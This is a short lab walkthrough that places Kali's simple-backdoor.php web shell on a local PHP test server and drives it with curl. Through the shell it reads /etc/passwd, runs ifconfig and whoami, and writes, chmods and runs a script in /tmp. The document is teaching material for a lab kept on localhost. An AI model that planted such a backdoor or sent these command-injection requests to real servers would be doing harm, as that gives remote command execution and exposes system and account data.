# Lab

## PHP Web Server

### Setup the directory

```bash
mkdir ~/webshell
cd ~/webshell
```

### Create a simple index.html

```bash
echo "<html><body><h1>My Web Server</h1></body></html>" > index.html
```

### Copy the php backdoor 

`simple-backdoor.php` is a tiny PHP script that reads a command from the cmd URL parameter and executes it directly on the server using system(), printing the output back to the browser. It essentially turns any web server running PHP into a remote command execution terminal for anyone who knows the URL.

```bash
cp /usr/share/webshells/php/simple-backdoor.php .
```

### Start the php web server 

```bash
php -S 127.0.0.1:8090 -t .
```

## Testing the php webshell using the backdoor script


### Dump /etc/password 

```bash
curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=cat+/etc/passwd"
```
<img width="644" height="595" alt="image" src="https://github.com/user-attachments/assets/972e4ade-8521-405a-90e2-ed84472102a2" />

### IP Address

```bash
curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=ifconfig"
```

<img width="543" height="343" alt="image" src="https://github.com/user-attachments/assets/e9f270f8-138b-4020-a0f2-924c26c26eeb" />

### Current User

```bash
curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=whoami"
```

<img width="511" height="95" alt="image" src="https://github.com/user-attachments/assets/d666f117-a34f-4bd4-8b69-14760cf62085" />


### Make a script and execute it 

#### Adding the script

```bash
curl 'http://127.0.0.1:8090/simple-backdoor.php?cmd=echo+%23!/bin/bash+>+/tmp/script.sh'
```

#### Add commands to the script

```bash
curl 'http://127.0.0.1:8090/simple-backdoor.php?cmd=echo+whoami+>>+/tmp/script.sh'
```

#### Make it executable

```bash
curl 'http://127.0.0.1:8090/simple-backdoor.php?cmd=chmod+%2Bx+/tmp/script.sh'
```

`chmod` changes file permissions, and `%2Bx` is the URL-encoded form of +x or executable (since + has special meaning in URLs) — so together it means "add execute permission" to the file, making it runnable as a script.


#### Run the script

```bash
curl 'http://127.0.0.1:8090/simple-backdoor.php?cmd=/tmp/script.sh'
```

`%23` is the URL-encoded form of `#`, so `%23!/bin/bash` decodes to `#!/bin/bash`, which is a shebang line that tells the OS to use `/bin/bash` as the interpreter when the script is executed.